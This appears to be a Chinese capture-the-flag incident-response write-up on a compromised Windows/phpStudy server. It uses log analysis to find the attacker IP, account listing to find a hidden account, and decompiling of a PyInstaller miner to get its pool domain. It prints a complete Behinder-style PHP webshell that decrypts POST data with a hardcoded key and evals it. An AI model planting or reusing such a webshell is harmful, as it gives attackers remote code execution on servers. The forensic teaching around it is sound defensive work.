# 题目
```
挑战内容-Web1
前景需要：
小李在值守的过程中，发现有CPU占用飙升，出于胆子小，就立刻将服务器关机，并找来正在吃苕皮的hxd帮他分析，这是他的服务器系统，请你找出以下内容，并作为通关条件：

1.攻击者的shell密码

2.攻击者的IP地址

3.攻击者的隐藏账户名称

4.攻击者挖矿程序的矿池域名(仅域名)

5.有实力的可以尝试着修复漏洞

相关账户密码
用户:administrator

密码:Zgsf@admin.com
```

# 攻击者的shell密码
# 攻击者的IP地址 :192.168.126.1
# 攻击者的隐藏账户名称 :hack168$
# 木马文件 :C:\phpstudy_pro\WWW\content\plugins\tips\icon_tips.gif
# 挖矿程序 :C:\Users\Administrator\Desktop\kuang.exe



# 1、攻击者的IP地址
## 文件 :C:\phpstudy_pro\Extensions\Apache2.4.39\logs\access.log.1708905600
## 筛选语句 :`awk '{print $1,$7}' access.log.1708905600  | sort | uniq -c | grep -v '::1' | grep '.php'
`
### 前提 :Nginx/Apache默认访问日志格式($1:客户端IP;$7:请求的URL路径)
### awk :按列切割、提取日志文本
### `awk '{print $1,$7}' access.log.1708905600` :读取日志文件,只输出第1列、第7列
### `sort` :把输出内容按行排列,为uniq去重统计做准备
### `uniq -c` :只对相邻重复行生效,统计'相同ip+请求路径'出现次数
### `grep '.php'`
![alt text](../img/image-38.png)
## 可以知道攻击者ip地址是192.168.126.1,因为它访问了上万次

## 筛选语句的改进 :`awk '{print $1,$7}' access.log.1708905600 | sort | uniq -c | grep -v '::1' | grep '\.php' | sort -nr`(高频请求放在最上面,找可疑访问)
![alt text](../img/image-39.png)



# 2、攻击者的shell密码
## 从上面的日志中分析得到shell文件的路径`/content/plugins/tips/shell.php?888666=619`;但是我的没有这个文件,只有一个gif文件
![alt text](../img/image-40.png)
## 这个php大概是这样的
```
<?php
  @error_reporting(0);
session_start();
$key="e45e329feb5d925b"; //该密钥为连接密码32位md5值的前16位，默认连接密码rebeyond
$_SESSION['k']=$key;
session_write_close();
$post=file_get_contents("php://input");
if(!extension_loaded('openssl'))
{
  $t="base64_"."decode";
  $post=$t($post."");

  for($i=0;$i<strlen($post);$i++) {
    $post[$i] = $post[$i]^$key[$i+1&15]; 
  }
}
else
{
  $post=openssl_decrypt($post, "AES128", $key);
}
$arr=explode('|',$post);
$func=$arr[0];
$params=$arr[1];
class C{public function __invoke($p) {eval($p."");}}
@call_user_func(new C(),$params);
?>

```



# 3、攻击者的隐藏账户名称
## 去计算机管理(compmgmt.msc)查看,发现一个可疑账户hack168$
![alt text](../img/image-41.png)

# wmic(Windows Management Instrumentation Command-line) :Windows管理规范命令行工具 

## `wmic useraccount get name,fullname,disabled` :查询系统中所有用户账户的用户名、全名以及是否被禁用的状态
## 与`net user`的区别 :`net user`默认不显示以`$`结尾的隐藏账户

## Powershell :`Get-LocalUser`、`Get-LocalUser | Select-Object Name, FullName, Enabled`



# 4、攻击者挖矿程序的矿池域名
## 先去任务管理器排查没有发现占用系统资源很高的程序;而在隐藏用户hack168$桌面发现kuang.exe
![alt text](../img/image-42.png)
## 搜索相关信息,字符串中出现了zETH、eTh、BTC等,说明与以太坊或比特币相关的挖矿行为
### `file Kuang.exe`
![alt text](../img/image-50.png)
### `cat Kuang.exe | python -c "import sys,re;print('\n',join(re.findall(r'[ -~]{4,}',sys.stdin.buffer.read().decode('latin-1'))))" | grep -Ei "stratum|pool|wth|btc|wallet|miner"`
![alt text](../img-2/image-1.png)
### `cat Kuang.exe | python -c "import sys,re;print('\n',join(re.findall(r'[ -~]{4,}',sys.stdin.buffer.read().decode('latin-1'))))" | grep -Ei "pool|mine|hash|stratum|eth|btc" | grep "\."`
![alt text](../img-2/image-2.png)
## 也可以将Kuang.exe放到kali里面分析(上面的命令是在windows的git里面的)
### `file Kuang.exe`
![alt text](../img-2/image-3.png)
### `strings Kuang.exe | grep -Ei "stratum|pool|eth|btc|wallet|miner"`
![alt text](../img-2/image-4.png)
### `strings Kuang.exe | grep -Ei "pool|mine|hash|stratum|eth|btc" | grep "\."` 
![alt text](../img-2/image-5.png)
## 下载pyinstxtractor-ng :`pip install pyinstxtractor-ng`
![alt text](../img/image-44.png)
## 提取pyc文件 :`pyinstxtractor-ng kuang.exe`后得到Kuang.exe_extracted文件
![alt text](../img/image-45.png)
![alt text](../img/image-46.png)
## 安装反编译工具(uncompyle6);因为我的python版本太高了,这里选择用pycdc.exe(https://github.com/extremecoders-re/decompyle-builds/releases)
![alt text](../img/image-43.png)
## pycdc.exe下载完成后放到Kuang.exe_extracted文件夹里
## 打开cmd运行`pycdc.exe Kuang.pyc > main.py`后反编译得到源码main.py
![alt text](../img/image-47.png)
## 打开main.py后得到矿池域名 :http://wakuang.zhigongshanfang.top
![alt text](../img/image-48.png)

## 这里也可以用在线pyc反编译网站(https://tool.lu/pyc/)
![alt text](../img/image-49.png)

## Kuang.exe :是pyinstaller打包成的单文件exe
## Kuang.exe_extracted :是pyinstxtractor-ng解包Pyinstallere打包的exe之后自动生成的文件夹
## Kuang.pyc :主程序字节码



# kuang.exe
# `python.exe -m pip install --upgrade pip` :先更新python
# `pip install pyinstxtractor-ng` :安装pyinstxtractor-ng将exe解包
# `pyinstxtractor-ng Kuang.exe` :解包PyInstaller打包的Python程序,提取出pyc文件



# 用kali下载pyinstxtractor.py来对这个Kuang.exe程序解包、反编译
## `wget https://raw.githubusercontent.com/extremecoders-re/pyinstxtractor/master/pyinstxtractor.py`
![alt text](../img-2/image-6.png)
## `python3 pyinstxtractor.py Kuang.exe`
![alt text](../img-2/image-7.png)
![alt text](../img-2/image-8.png)
## `git clone https://github.com/zrax/pycdc.git`
![alt text](../img-2/image-9.png)
## `cd pycdc && cmake . && make` :编译
![alt text](../img-2/image-10.png)
## `./pycdc ../Kuang.exe` :编译完成后,使用pycdc反编译提取出主文件
![alt text](../img-2/image-11.png)